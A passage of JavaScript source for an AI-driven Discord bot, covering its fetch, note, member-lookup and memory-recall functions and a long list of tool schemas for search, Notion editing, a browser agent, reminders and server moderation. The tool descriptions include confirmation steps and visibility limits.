    const type = res.headers.get('content-type') || '';
    if (!/text|json|xml|markdown/.test(type)) return `Not a text page (${type}).`;
    const buf = await res.arrayBuffer();
    const raw = new TextDecoder().decode(buf.slice(0, 2_000_000));
    let text = type.includes('html') ? htmlToText(raw) : raw;
    // Client-rendered pages come back nearly empty: read them through a renderer (MTS only, public pages).
    if (type.includes('html') && text.length < 600) {
      const r = await fetch(`https://r.jina.ai/${u.href}`, { headers: { Accept: 'text/plain' }, signal: AbortSignal.timeout(20000) }).catch(() => null);
      if (r?.ok) { const t = await r.text(); if (t.length > text.length) text = t; }
    }
    return `${u.href}\n\n${truncate(text, 20000)}${text.length < 400 ? browserHint(ctx, u, 0) : ''}`;
  }
  return 'Too many redirects.';
}

// ---------- memory and follow-through ----------

async function save_note(args, ctx) {
  const note = truncate(String(args.note || '').trim(), 500);
  if (!note) return 'Empty note.';
  if (ctx.dryRun) return `[dry run] Noted for ${ctx.asker.name}: "${note}"`;
  const n = q('SELECT COUNT(*) n FROM user_notes WHERE user_id = ?').get(ctx.asker.id).n;
  if (n >= 30) q('DELETE FROM user_notes WHERE id = (SELECT id FROM user_notes WHERE user_id = ? ORDER BY created_at LIMIT 1)').run(ctx.asker.id);
  // Remember where it was said: a note from exec only comes back in places exec's readers already share.
  q('INSERT INTO user_notes (user_id, note, created_at, channel_id) VALUES (?,?,?,?)').run(ctx.asker.id, note, Date.now(), ctx.vis?.place?.privateThread ? ctx.channelId : ctx.vis?.place?.baseId || ctx.channelId);
  return `Noted for ${ctx.asker.name}: "${note}"`;
}

// ---------- people ----------

async function find_member(args, ctx) {
  let hits = findMembers(args.name, 5);
  // Real names ("Ada", "Ada Lovelace") resolve through the people directory.
  const s = String(args.name || '').toLowerCase().trim();
  const byReal = allPeople().filter((p) => p.discord_id && [p.real_name, p.first_name, ...(p.nicknames || [])].some((n) => n && n.toLowerCase().includes(s)));
  for (const p of byReal) if (!hits.some((h) => h.id === p.discord_id)) hits = [...findMembers(p.discord_id, 1), ...hits];
  hits = hits.slice(0, 5);
  if (!hits.length) return `No current server member matches "${args.name}". They may go by another name (try a username or part of it), or may have left the server; search_messages by author can still find their messages.`;
  const out = [];
  for (const m of hits) {
    const roles = roleNamesFor(m.id);
    // Activity only from channels this answer is allowed to draw on.
    const rows = q(`SELECT channel_id, parent_id, thread_private, channel_name, count(*) n, max(created_at) last
                    FROM messages WHERE author_id = ? GROUP BY channel_id ORDER BY n DESC`).all(m.id);
    const seen = [];
    let total = 0, last = 0;
    for (const r of rows) {
      if (!(await ctx.vis.canSeeRow(r))) continue;
      total += r.n; last = Math.max(last, r.last);
      if (seen.length < 6) seen.push(`#${r.channel_name} (${r.n})`);
    }
    out.push([
      `${m.display_name} <@${m.id}>${m.is_bot ? ' (bot)' : ''}`,
      `  username: ${m.username || '?'}${m.global_name && m.global_name !== m.display_name ? `, also known as ${m.global_name}` : ''}`,
      `  roles: ${roles.length ? roles.join(', ') : '(none)'}`,
      personDetail(m.id) ? `  ${personDetail(m.id)}` : null,
      m.joined_at ? `  joined the server: ${fmtTime(m.joined_at, true)}` : null,
      `  messages you can cite: ${total}${last ? `, last active ${fmtTime(last, true)}` : ''}${seen.length ? `, mostly in ${seen.join(', ')}` : ''}`,
    ].filter(Boolean).join('\n'));
  }
  return `${out.join('\n\n')}\n\nTo ping someone, write their mention exactly as shown, e.g. <@${hits[0].id}>.`;
}

// ---------- registry ----------

const fn = (name, description, properties = {}, required = []) => ({
  type: 'function', function: { name, description, parameters: { type: 'object', properties, required } },
});
const str = (description) => ({ type: 'string', description });

// Memory layer as a tool: the speculative read started with the question is reused when the ask is the same.
const words = (t) => new Set(String(t || '').toLowerCase().match(/[a-z0-9]{3,}/g) || []);
function sameAsk(a, b) {
  const x = words(a), y = words(b);
  if (!x.size || !y.size) return true;
  let n = 0; for (const w of x) if (y.has(w)) n++;
  return n / Math.min(x.size, y.size) >= 0.6;
}
export async function deep_recall(args, ctx) {
  if (!ctx?.place) return 'Memory layer unavailable here; use search_messages.';
  const ask = String(args.question || '').trim() || ctx.question;
  let h = ctx.recall;
  if (!h || !sameAsk(ask, h.question)) {
    h = startRecall({ guild: ctx.guild, botId: ctx.client?.user?.id, place: ctx.place, question: ask, recent: ctx.recent || '', askerName: ctx.asker?.name, acct: (ctx.layers ||= []) });
    if (!ctx.recall) ctx.recall = h;
  }
  const r = await h.promise;
  ctx.recallSeen = true;
  if (!r) return 'Memory layer unavailable right now (timeout or error). Use search_messages and read_channel instead.';
  return `Memory layer (it read all ${r.count} messages this audience can see, not search snippets; [link] = jump link to that message, cite them):\n${r.text}`;
}

export const TOOL_SCHEMAS = [
  fn('deep_recall', 'The memory layer: a 1M-context model that has read EVERY message in every channel and thread this audience can see, the whole server history, and returns the relevant messages quoted with jump links, the latest decision first, and what the history does not say. It takes 20-40 seconds, so first try the knowledge blocks, the archive (when loaded) and search_messages. Call it when those do not settle a question about this server\'s past (who built or said what, club decisions, plans, "what did we land on", status across channels), or when a note says a read is already running for this question. Pass a sharper question only for a different angle than the one asked.', {
    question: str('Optional. What to look for, if different from the question asked (e.g. "what the board decided about the spring logo").'),
  }),
  fn('search_messages', 'Keyword search over the Discord server history (all channels and threads the asker can see). Returns messages with dates, channel, author and jump links. Run several searches with different keywords and synonyms when the first misses.', {
    query: str('Keywords. Matching is OR over words with stemming, so include likely words and synonyms, e.g. "meeting saturday room time". Leave empty to list newest messages for the filters.'),
    channel: str('Optional channel or thread name (e.g. "team-chat", "announcements") or "here" for the current channel. Includes threads of a channel.'),
    author: str('Optional part of the author display name.'),
    after: str('Optional start date YYYY-MM-DD (or "7d").'),
    before: str('Optional end date YYYY-MM-DD (exclusive).'),
    sort: { type: 'string', enum: ['relevance', 'recent', 'newest'], description: 'relevance (default), recent (relevance with a strong recency boost: use for "next", "latest", "this week"), newest (pure date order).' },
    limit: { type: 'integer', description: 'Max results, default 12, max 25.' },
  }),
  fn('read_channel', 'Read messages in order from one channel or thread: for catch-ups, full conversations, or the context around a search hit.', {
    channel: str('Channel or thread name, id, or "here".'),
    since: str('Optional start, YYYY-MM-DD or "3d".'),
    before: str('Optional end, YYYY-MM-DD.'),
    around: str('Optional message id: return about 12 messages before and after it.'),
    limit: { type: 'integer', description: 'Max messages, default 50, max 200 (newest within the window).' },
  }, ['channel']),
  fn('list_channels', 'List channels and threads usable here, with who can read each. Pass query to find a channel or thread by name (includes old threads), e.g. "standup".', { query: str('Optional part of a channel or thread name.') }),
  fn('find_member', 'Look up a server member by name or username: their mention syntax for pinging, roles/titles, join date, and where they are active. Use for "who is X", "is X in MTS", or to ping someone not in the roles block.', {
    name: str('Display name, username, or part of it.'),
  }, ['name']),
  fn('get_events', 'List the server scheduled events (Events tab) with times, places and links.'),
  fn('get_summaries', 'Nightly per-channel daily summaries. Good for "what happened this week".', {
    channel: str('Optional channel name.'), after: str('Optional YYYY-MM-DD.'), before: str('Optional YYYY-MM-DD.'),
  }),
  fn('github_repos', `List repos in the club GitHub org ${cfg.githubOrg}.`),
  fn('github_read', 'Read a GitHub repo README and top-level files, a directory, or a file.', {
    repo: str(`Repo name in ${cfg.githubOrg}, or owner/repo.`), path: str('Optional file or directory path.'),
  }, ['repo']),
  fn('github_search', `Search issues/PRs (default), repos, or code in ${cfg.githubOrg}.`, {
    query: str('Search words.'), type: { type: 'string', enum: ['issues', 'repos', 'code'] },
  }, ['query']),
  fn('web_search', 'Search the internet. source=web (default) for anything outside the server: news, companies, people, products, docs, prices, how-tos. source=papers for arXiv research papers, hackernews for tech news and discussion, wikipedia for background. Then fetch_url the best results; for research, search several angles and open 3-5 sources.', {
    query: str('Search query, phrased like you would type it into a search engine.'),
    source: { type: 'string', enum: ['web', 'papers', 'hackernews', 'wikipedia'], description: 'Default web.' },
    recency: { type: 'string', enum: ['day', 'week', 'month'], description: 'Only recent results (use for news, "latest", "this week").' },
    limit: { type: 'integer', description: 'Results, default 6, max 10.' },
  }, ['query']),
  fn('fetch_url', 'Open a web page (from the conversation, server history or a web_search result) and return its text. Notion, Google Docs/Slides/Sheets/Forms/Drive and Wispr Flow links are read through the doc reader. Discord message links open the message in context.', { url: str('http(s) URL') }, ['url']),
  fn('read_doc', 'Read the full text of an internal doc: a Notion page or database (e.g. the task dashboard), Google Doc/Slides/Sheet/Form, Drive folder or Wispr Flow meeting note. Pass a link or a title from the DOCS block. Always reads the latest version.', {
    doc: str('Doc URL, or its title from the DOCS block.'), offset: { type: 'integer', description: 'Character offset for long docs.' },
  }, ['doc']),
  fn('search_docs', 'Keyword search across every internal doc shared in the server (Notion, Google Docs, Slides, Wispr notes). Returns matching passages with the doc link.', {
    query: str('Keywords.'), limit: { type: 'integer', description: 'Max passages, default 8.' },
  }, ['query']),
  fn('browser_task', `Your own computer: ${cfg.browser.backend === 'safari-preview' ? 'Safari Technology Preview on a Mac' : cfg.browser.backend === 'notte' ? 'a real Chrome browser in the cloud, run by Notte' : cfg.browser.backend === 'local' ? 'a browser on a Mac' : 'a real Chrome browser on AWS'}, driven by you (it sees the screen, clicks, types, drags and reads pages). Use it for anything that needs clicking, typing or looking at a page: Reddit, X, LinkedIn, Instagram and other sites that turn a plain fetch away, sign-ups, RSVPs and registrations, forms, dashboards and account pages, multi-step flows across sites, playing or solving puzzles and games (Krillion, Wordle, anything), comparing things across pages, or a screenshot of a site. It posts a live link people can watch, and a screenshot of the final screen is attached to your reply automatically. Takes 30 seconds to 20 minutes. ${cfg.browser.backend === 'agentcore' ? 'The computer stays on for hours between asks with its tabs, cookies and logins, and it' : 'The browser stays open for a while between asks from the same person in the same channel, and it'} remembers what it learned about each site, so a follow-up ("now click submit", "play again", "go back and check X") continues where it left off. When a site needs a login, CAPTCHA or code only a person has, ${cfg.browser.backend === 'agentcore' ? 'it sends the asker a take-over link and waits' : cfg.browser.backend === 'notte' ? 'it solves most CAPTCHAs itself and stops at a login nobody saved, never by asking for a password in chat' : 'only the owner of the Mac can take over, never by sending a password in chat'}. For reading one page or a quick fact, fetch_url and web_search are faster.`, {
    goal: str('The whole task in plain words, self-contained: what to do, on which site, every detail from the chat it needs (names, dates, choices, text to enter, strategy, what counts as done) and what to report back. Ask for what the answer needs, never "everything on the page": each extra item is more pages and more waiting. It can\'t see this chat. Name the site exactly as the asker did; never add alternative or guessed domains ("X or Y").'),
    start_url: str('Optional: the exact page to start on, only when the asker gave it or it is the official site you are sure of (Krillion is https://krillion.io). Never a guessed or look-alike domain; leave it out if unsure and name the site in the goal.'),
    fresh: { type: 'boolean', description: 'Restart the computer\'s browser session (rarely needed: logins and cookies survive, open tabs don\'t).' },
  }, ['goal']),
  fn('notion_find', 'Live read of the Notion databases shared here (task dashboards and trackers): each row with its columns, the column types and their options, and whether you can edit it. query narrows to rows matching a task ID (UIUC-2), a title or words from it; status keeps rows with that status. Fresher than read_doc: use it for "what is X\'s status right now" and to find the exact row before an edit.', {
    doc: str('Optional: the doc link or title from DOCS (default: every Notion doc shared here).'),
    database: str('Optional: database name when a doc has several.'),
    query: str('Optional: a task ID, title or distinctive words.'),
    status: str('Optional: only rows with this status.'),
    limit: { type: 'integer', description: 'Max rows (default 25).' },
  }),
  fn('notion_edit', 'Change a Notion doc shared here, as the club\'s Notion account. update: set columns on one row: row = its task ID (UIUC-2), title or distinctive words, or link; set = {"Status": "Done"} with any column by name (status and select take existing options, and words like complete/finished/merged map to Done; also text, numbers, dates, checkboxes, URLs, multi-select lists). create: add a row (title, set). comment: comment on a row or page (text). append: add lines to the end of a row\'s page or a doc page (text; "- " bullets, "[ ] " to-dos, "# " headings). replace_text: swap find for replace on a page. undo: reverse your last Notion edit here (or edit_id). history: your recent Notion edits here. Returns old -> new as Notion shows it after the write, with an edit number; a result starting "Not done" changed nothing.', {
    action: str('update (default) | create | comment | append | replace_text | undo | history'),
    row: str('The row: task ID (UIUC-2), its title or distinctive words, or its Notion link.'),
    set: { type: 'object', description: 'Columns to set, by name, e.g. {"Status": "Done"} or {"Assignee": "Ada", "Due Date": "2026-12-18"}.', additionalProperties: true },
    doc: str('Optional: which Notion doc (link or title from DOCS). Default: every Notion doc shared here.'),
    database: str('Optional: database name when a doc has several.'),
    title: str('create: the new row\'s title.'),
    text: str('comment / append: the text.'),
    find: str('replace_text: the text to find.'),
    replace: str('replace_text: the new text.'),
    all: { type: 'boolean', description: 'replace_text: change every match.' },
    edit_id: str('undo: the Notion edit number (default: your last one here).'),
  }, ['action']),
  fn('post_message', 'Post a message right now in a channel or thread (this one or another), e.g. "test it in the standup thread", "tell #team-chat the meeting moved", "ping Ada in her thread". Only where the asker could post themselves. Write @handle to ping people. Returns the link of the posted message; if it returns "Not posted", nothing was sent.', {
    channel: str('Where: "here", a #channel, a thread name (partial is fine, e.g. "standup"), "thread name in #parent", or a channel link/id.'),
    text: str('Exactly what to post. Only what the asker asked to send; nothing else from this conversation.'),
  }, ['channel', 'text']),
  fn('create_reminder', 'Schedule a post for later, once or on repeat, in this channel or another channel/thread. Use for reminders, nags and recurring pings ("remind @ada every day at 10am and 10pm in the standup thread until we say stop"). Returns the reminder id; if it returns "Not scheduled", nothing was saved.', {
    text: str('What to post, written as the message itself, with @handles for anyone to ping, e.g. "@adalove the demo slides are due Friday".'),
    channel: str('Where to post it: "here" (default), a #channel, a thread name (partial is fine), "thread name in #parent", or a link/id.'),
    when: str('First time, ISO 8601 with UTC offset (e.g. 2026-12-15T09:00:00-06:00). Omit for a repeat schedule to start at its next slot.'),
    repeat_times: { type: 'array', items: { type: 'string' }, description: 'For recurring: local times of day, e.g. ["10:00","22:00"].' },
    repeat_days: { type: 'array', items: { type: 'string' }, description: 'Optional days for recurring: ["mon","wed"], ["weekdays"]. Default every day.' },
    repeat_every_minutes: { type: 'integer', description: 'Alternative recurring: every N minutes (min 60).' },
    until: str('Optional end, ISO 8601. Recurring reminders default to 30 days.'),
    stop_by: { type: 'array', items: { type: 'string' }, description: 'Other people allowed to cancel it (handles), e.g. ["gracehop"]. The creator and admins always can.' },
  }, ['text']),
  fn('list_reminders', 'List pending reminders: the asker\'s, and ones scheduled from or posting to this channel. scope "all" adds every reminder visible here.', { scope: str('"here" (default) or "all".') }),
  fn('cancel_reminder', 'Cancel (stop) a pending or recurring reminder by id. Use list_reminders first if you do not know the id.', { id: { type: 'integer' } }, ['id']),
  fn('save_note', 'Remember a fact the asker tells you about themselves (e.g. "I am on the demo night crew"). Only use when they ask you to remember something.', { note: str('The note.') }, ['note']),
  fn('member_info', 'Live Discord profile of one member: roles, join date, account age, boost, timeout state, avatar link (and their mod record when an operator asks). "me" for the asker.', { member: str('Handle, name, mention, id or "me".') }, ['member']),
];

// Server administration: only offered to operators, outside #general (see admin.js).
export const ADMIN_SCHEMAS = [
  fn('server_info', 'Live server layout for admin work: my permissions and what is missing, roles with member counts and whether I can assign them, members without roles, auto-role status, and every category and channel with last activity, message counts and who can read it.', { section: str('"all" (default), "permissions", "roles" or "channels".') }),
  fn('cleanup_report', 'Read-only cleanup analysis: empty categories, channels with no or old messages, empty and duplicate threads, idle threads, members without roles, possible spam accounts. Run this before proposing a cleanup.', { idle_days: { type: 'integer', description: 'Idle threshold in days (default 60).' } }),
  fn('manage_channel', 'Create or change a channel or category. Actions: create, clone, rename, set_topic, slowmode, move (to a category), position, lock / unlock (read-only for everyone), archive (move to the Archive category, read-only; reversible), make_private (only given roles/users can see it), allow / deny (a permission for one role or member), sync_permissions, delete (needs confirmation). Everything except delete is undoable.', {
    action: str('create | clone (copy a channel with its permissions, no messages) | rename | set_topic | slowmode | move | position | lock | unlock | archive | make_private | allow | deny | sync_permissions | delete'),
    channel: str('The channel or category (name, #name, link or id). Not needed for create.'),
    name: str('New name (create, rename).'), type: str('create only: text (default), voice, category, announcement, forum, stage.'),
    category: str('Category for create or move.'), topic: str('Topic (create, set_topic).'),
    slowmode_seconds: { type: 'integer' }, position: { type: 'integer' }, sync_permissions: { type: 'boolean' },
    private_to_roles: { type: 'array', items: { type: 'string' }, description: 'Roles that can see it (create, make_private), e.g. ["mts"].' },
    private_to_users: { type: 'array', items: { type: 'string' }, description: 'Members that can see it (create, make_private).' },
    role: str('allow/deny: the role.'), member: str('allow/deny: the member.'),
    permissions: { type: 'array', items: { type: 'string' }, description: 'allow/deny: view, send, threads, history, react, connect, speak.' },
    reason: str('Short reason for the audit log.'),
  }, ['action']),
  fn('manage_thread', 'Change threads. Actions: archive, unarchive, lock (locks and archives; only mods reopen), unlock, rename, add_member, remove_member, delete (needs confirmation), bulk_archive / bulk_lock (every open thread in a channel idle for idle_days).', {
    action: str('archive | unarchive | lock | unlock | rename | add_member | remove_member | delete | bulk_archive | bulk_lock'),
    thread: str('The thread (name, link or id).'), channel: str('bulk actions: the parent channel.'), idle_days: { type: 'integer' },
    name: str('rename: new name.'), member: str('add_member/remove_member: who.'), reason: str('Short reason.'),
  }, ['action']),
  fn('manage_role', 'Roles. Actions: add / remove (give or take a role from members: named members, everyone holding from_role, and/or everyone with no roles), list_members, create (no permissions), edit (name, color, hoist, mentionable), delete (needs confirmation). Giving or taking a role waits for a yes unless the asker\'s own message names the role and each person (or the from_role); batches over 10 and removing MTS always wait. Before saying who holds a role, call list_members. I can only manage roles below mine that are not managed or Administrator.', {
    action: str('add | remove | list_members | create | edit | delete'),
    role: str('Role name, mention or id ("mts" = member of technical staff, "member").'),
    members: { type: 'array', items: { type: 'string' }, description: 'Members by handle, name, mention or id.' },
    from_role: str('add/remove for everyone who holds this other role.'), members_without_roles: { type: 'boolean', description: 'add/remove for everyone with no roles.' },
    name: str('create/edit: name.'), color: str('create/edit: hex like #5865F2.'), hoist: { type: 'boolean' }, mentionable: { type: 'boolean' }, reason: str('Short reason.'),
  }, ['action']),
  fn('moderate', 'Moderation, like Dyno/Carl-bot. warn (logged case, DMs them, runs the warn escalation if set), timeout (duration "10m", "2h", "3d", max 28d) / untimeout, kick (confirm), ban (confirm; delete_days 0-7), tempban (confirm; auto-unban after duration), softban (confirm; ban+unban to wipe their recent messages), unban (by username or id), nickname, dehoist (strip symbol-first names), voice_move / voice_disconnect / voice_mute / voice_unmute / voice_deafen / voice_undeafen, purge (bulk-delete up to 200 recent messages; filters: from_member, contains, bots_only, humans_only, links, attachments, images, embeds, mentions, after/before message link; confirm), delete_message (link; confirm unless mine), pin / unpin. members[] runs one action on several people. Every warn/timeout/kick/ban becomes a numbered case in infractions. Warn/timeout/kick/ban DM the person first unless notify=false. Admins, operators and anyone above my role are never moderated.', {
    action: str('warn | timeout | untimeout | kick | ban | tempban | softban | unban | nickname | dehoist | voice_move | voice_disconnect | voice_mute | voice_unmute | voice_deafen | voice_undeafen | purge | delete_message | pin | unpin'),
    member: str('Who (handle, name, mention or id).'), members: { type: 'array', items: { type: 'string' }, description: 'Several people for the same action (max 50).' },
    duration: str('timeout/tempban length: "10m", "2h", "3d", "1w". Bare number = minutes.'), minutes: { type: 'integer', description: 'Old style timeout length.' },
    notify: { type: 'boolean', description: 'DM the person about warn/timeout/kick/ban (default true).' },
    nickname: str('New nickname (empty clears it).'),
    delete_days: { type: 'integer', description: 'ban/softban: delete their last 0-7 days of messages.' },
    channel: str('purge: the channel (default here). voice_move: the voice channel to move them to.'),
    count: { type: 'integer', description: 'purge: how many to delete (max 200).' },
    from_member: str('purge: only this member.'), contains: str('purge: only messages containing this.'),
    bots_only: { type: 'boolean' }, humans_only: { type: 'boolean' }, links: { type: 'boolean', description: 'purge: only messages with links.' },
    attachments: { type: 'boolean' }, images: { type: 'boolean' }, embeds: { type: 'boolean' }, mentions: { type: 'boolean', description: 'purge: only messages that mention people.' },
    after: str('purge: only messages after this message link/id.'), before: str('purge: only messages before this message link/id.'),
    message: str('Message link (pin, unpin, delete_message).'), reason: str('Short reason (audit log, DM, case).'),
  }, ['action']),
  fn('auto_roles', 'Roles for people who join. show: current setup. set: roles every new member gets (e.g. ["member"]), optional min_account_age_days (younger accounts are held and flagged in review_channel, anti-spam), optional welcome_channel + welcome_text ({user} pings them, {name} is their name; "none" turns it off). disable. backfill: give the roles to everyone who already joined with no roles (confirm if many).', {
    action: str('show | set | disable | backfill'), roles: { type: 'array', items: { type: 'string' } },
    min_account_age_days: { type: 'integer' }, review_channel: str('Where held joins are flagged (default: where it was set up).'),
    welcome_channel: str('Channel for a welcome message, or "none".'), welcome_text: str('Welcome text with {user} / {name}.'),
  }, ['action']),
  fn('admin_log', 'Admin history. list: recent admin actions with ids (who, what, undoable). undo: reverse one by id (roles, renames, topics, moves, archives, locks, access changes, timeouts, nicknames, pins, bans, empty new channels). "Undo that" / "undo what you did" means the whole ask: pass batch=true with any one id from it and every action from that ask is reversed.', {
    action: str('list (default) | undo'), id: { type: 'integer' }, limit: { type: 'integer' },
    batch: { type: 'boolean', description: 'undo: reverse every action from the same ask as this id, not just this one.' },
  }),
  fn('self_review', 'Your own lessons from feedback (you learn them every few hours from how people react in the internal channels). list: lessons active here and open code issues. review: rerun the review now. add: an operator teaches you a lesson ("remember to..."); it stays in this channel\'s tier. retire/restore: by id when a lesson is wrong or comes back.', {
    action: str('list (default) | review | add | retire | restore'), text: str('add: the lesson as one instruction to yourself.'), id: { type: 'integer' },
  }),
  fn('confirm_admin_action', 'Run (or cancel) destructive actions waiting for a go-ahead in this channel. Any operator here may say yes to any of them. Only when the CURRENT message is a yes (yes, do it, go ahead, confirm) or a no to what the "Waiting for go-ahead" note lists. Leave code empty for the newest; all=true when the yes covers everything waiting ("yes to both").', {
    code: str('Code from the note; empty = the newest waiting action.'),
    all: { type: 'boolean', description: 'Confirm (or cancel) every action waiting in this channel.' },
    cancel: { type: 'boolean', description: 'The operator said no / cancel: drop it, change nothing.' },
  }),
  fn('infractions', 'Mod cases (like Dyno/Carl-bot warnings). list: one member\'s record (active warnings and every case) or the newest cases server-wide. remove: void one case by case_id. clear: void all of a member\'s warnings. note: private staff note on a member. escalation: show, or set with rules, e.g. [{"warns":3,"action":"timeout","minutes":60},{"warns":5,"action":"kick"}] (empty list turns it off).', {
    action: str('list (default) | remove | clear | note | escalation'), member: str('Whose record.'), case_id: { type: 'integer' }, text: str('note: the note.'), limit: { type: 'integer' },
    rules: { type: 'array', items: { type: 'object', properties: { warns: { type: 'integer' }, action: { type: 'string', enum: ['timeout', 'kick'] }, minutes: { type: 'integer' } } } },
  }),
  fn('lockdown', 'Raid/emergency lockdown: lock stops everyone posting in every public channel at once (confirm), with an optional notice posted in each; unlock restores each channel exactly; status.', {
    action: str('lock | unlock | status'), notice: str('lock: short message posted in each locked channel.'), reason: str('Short reason.'),
  }, ['action']),
  fn('automod', 'Discord\'s built-in AutoMod (enforced by Discord itself, instantly, even if I\'m down). list: current rules. create: type keyword (block words; * wildcards), regex, invites (Discord invite links), links (any URL), preset (profanity / sexual / slurs lists), spam (Discord\'s spam detector), mention_spam (too many mentions in one message, plus raid protection), profile (block bad names/bios). Each rule can block the message (with custom_message), send an alert to a staff channel, and/or timeout the sender (keyword/regex/invites/links/mention_spam). exempt_roles / exempt_channels skip it. edit (same params), enable, disable, delete (confirm). Discord allows 6 keyword-type rules and 1 each of spam, mention_spam, preset.', {
    action: str('list | create | edit | enable | disable | delete'), rule: str('edit/enable/disable/delete: rule name or id.'),
    type: str('keyword | regex | invites | links | preset | spam | mention_spam | profile'), name: str('Rule name.'),
    keywords: { type: 'array', items: { type: 'string' }, description: 'Words/phrases; *word* matches inside words.' },
    regex: { type: 'array', items: { type: 'string' }, description: 'Rust-flavored regex patterns (max 10).' },
    allow: { type: 'array', items: { type: 'string' }, description: 'Words that never trigger it.' },
    presets: { type: 'array', items: { type: 'string', enum: ['profanity', 'sexual', 'slurs'] } },
    mention_limit: { type: 'integer', description: 'mention_spam: max unique mentions per message (default 5).' }, raid_protection: { type: 'boolean' },
    block: { type: 'boolean', description: 'Block the message (default true).' }, custom_message: str('What the sender sees when blocked (max 150 chars).'),
    alert_channel: str('Staff channel that gets an alert.'), timeout: str('Also time the sender out, e.g. "10m".'),
    exempt_roles: { type: 'array', items: { type: 'string' } }, exempt_channels: { type: 'array', items: { type: 'string' } },
    enabled: { type: 'boolean' }, reason: str('Short reason.'),
  }, ['action']),
  fn('role_panel', 'Self-assign role menus (reaction roles, done with buttons or a dropdown): people click to add or remove roles themselves. create: post a panel in a channel with roles (names, or objects with label/emoji/description), mode multi (any) or single (pick one), style buttons (<=10) or menu. add_roles / remove_roles / edit (title, description, mode) update a posted panel; delete removes it; list. Roles with access or mod powers (MTS, admin, mod perms) are refused.', {
    action: str('list | create | add_roles | remove_roles | edit | delete'), panel: { type: 'integer', description: 'Panel id (default newest).' },
    channel: str('create: where to post it.'), title: str('Panel title.'), description: str('Panel text.'),
    roles: { type: 'array', items: { anyOf: [{ type: 'string' }, { type: 'object', properties: { role: { type: 'string' }, label: { type: 'string' }, emoji: { type: 'string' }, description: { type: 'string' } } }] } },
    mode: str('multi (default) | single'), style: str('buttons (default) | menu'),
  }, ['action']),
  fn('logging', 'Server logs to a staff-only channel, like Dyno/Carl-bot logs. set: channel plus types: messages (edits and deletes, with the text when everyone there could read the source), members (joins with account age, leaves, nickname/role/timeout changes), moderation (bans, unbans and every admin action I take), server (channels and roles created/deleted). show, disable. Refuses public channels.', {
    action: str('show | set | disable'), channel: str('The staff log channel.'), types: { type: 'array', items: { type: 'string', enum: ['messages', 'members', 'moderation', 'server'] } },
  }, ['action']),
  fn('announce', 'Post as the bot: send a message with optional embed (title, description, color hex, fields, image, footer), a native Discord poll (question, 2-10 answers, duration_hours, multi), pin it, or publish it to following servers (announcement channels). edit / delete one of my messages by link; publish; end_poll. Never pings @everyone, @here or roles; user mentions <@id> work.', {
    action: str('send (default) | edit | delete | publish | end_poll'), channel: str('send: where (default here).'), message: str('edit/delete/publish/end_poll: my message link.'),
    text: str('Message text.'),
    embed: { type: 'object', properties: { title: { type: 'string' }, description: { type: 'string' }, color: { type: 'string' }, url: { type: 'string' }, image_url: { type: 'string' }, thumbnail_url: { type: 'string' }, footer: { type: 'string' }, fields: { type: 'array', items: { type: 'object', properties: { name: { type: 'string' }, value: { type: 'string' }, inline: { type: 'boolean' } } } } } },
    poll: { type: 'object', properties: { question: { type: 'string' }, answers: { type: 'array', items: { type: 'string' } }, duration_hours: { type: 'integer' }, multi: { type: 'boolean' } } },
    pin: { type: 'boolean' }, publish: { type: 'boolean' },
  }),
  fn('manage_event', 'Discord scheduled events (Events tab). list; create (name, start, optional end, description, location for in-person or voice_channel for a voice/stage event); edit; start; end; cancel; delete.', {
    action: str('list | create | edit | start | end | cancel | delete'), event: str('Existing event name or id.'), name: str('Event name.'),
    start: str('ISO 8601 with UTC offset, e.g. 2026-12-12T19:00:00-06:00.'), end: str('ISO 8601 with offset (default start + 2h).'),
    description: str('Event description.'), location: str('In-person place, e.g. "Siebel CS 2405".'), voice_channel: str('Voice or stage channel instead of a location.'), image_url: str('Cover image URL.'), reason: str('Short reason.'),
  }, ['action']),
  fn('manage_invite', 'Server invites. list (uses, inviter, expiry); create (channel, expires_hours: 0 = never, max_uses, temporary); delete (code or link).', {
    action: str('list | create | delete'), channel: str('create: channel the invite opens (default here).'), expires_hours: { type: 'integer' }, max_uses: { type: 'integer' }, temporary: { type: 'boolean' }, code: str('delete: code or link.'), reason: str('Short reason.'),
  }, ['action']),
  fn('manage_emoji', 'Custom emoji. list (with stickers); add (name + image_url, or "attachment" for an image attached to the asker\'s message); rename; delete (confirm).', {
    action: str('list | add | rename | delete'), emoji: str('Existing emoji name or <:name:id>.'), name: str('New name.'), image_url: str('PNG/JPG/GIF URL or "attachment".'), reason: str('Short reason.'),
  }, ['action']),
  fn('giveaway', 'Giveaways with an Enter button (click again to leave). start: prize, duration ("2h", "3d") or ends_at, winners count, optional required_role, channel. I draw automatically at the end and ping the winners. end (draw now), reroll (new winners), cancel, list.', {
    action: str('list | start | end | reroll | cancel'), giveaway: { type: 'integer', description: 'Giveaway id (default newest).' },
    prize: str('What they win.'), duration: str('e.g. "1d".'), ends_at: str('ISO 8601 with offset instead of duration.'), winners: { type: 'integer' }, required_role: str('Only members with this role can win.'), channel: str('Where to post (default here).'),
  }, ['action']),
  fn('tickets', 'Support tickets. create_panel: post a panel with an "Open a ticket" button in a text channel; each click opens a private thread for that person plus staff_roles members, with a Close button. close: close a ticket thread (here or named). list: panels and open tickets.', {
    action: str('list | create_panel | close'), channel: str('create_panel: the text channel.'), title: str('Panel title.'), description: str('Panel text.'), button: str('Button label.'),
    staff_roles: { type: 'array', items: { type: 'string' }, description: 'Roles added to every ticket.' }, ticket: str('close: the ticket thread (default here).'),
  }, ['action']),
  fn('audit_log', 'Read Discord\'s audit log: who deleted/changed/banned/kicked what and when. Filter by type (ChannelDelete, ChannelUpdate, MemberBanAdd, MemberKick, MemberRoleUpdate, MemberUpdate, MessageDelete, MessageBulkDelete, RoleUpdate, InviteCreate, AutoModerationBlockMessage...) and/or the user who did it.', {
    type: str('Optional AuditLogEvent name.'), user: str('Optional: who did it.'), limit: { type: 'integer', description: 'Default 15, max 50.' },
  }),
  fn('manage_server', 'Server settings. show; edit any of: name, description, icon_url, verification_level (none | low | medium | high | very_high), explicit_filter (off | no_roles | all), default_notifications (all | mentions), system_channel / rules_channel ("none" clears). Undoable.', {
    action: str('show | edit'), name: str('Server name.'), description: str('Server description.'), icon_url: str('Icon image URL.'),
    verification_level: str('none | low | medium | high | very_high'), explicit_filter: str('off | no_roles | all'), default_notifications: str('all | mentions'),
    system_channel: str('Join/boost message channel, or "none".'), rules_channel: str('Rules channel, or "none".'), reason: str('Short reason.'),
  }, ['action']),
  fn('starboard', 'Starboard: messages that get threshold reactions of emoji (default 3 ⭐) are reposted to a channel. Only messages from channels everyone there can read. show, set (channel, threshold, emoji), disable.', {
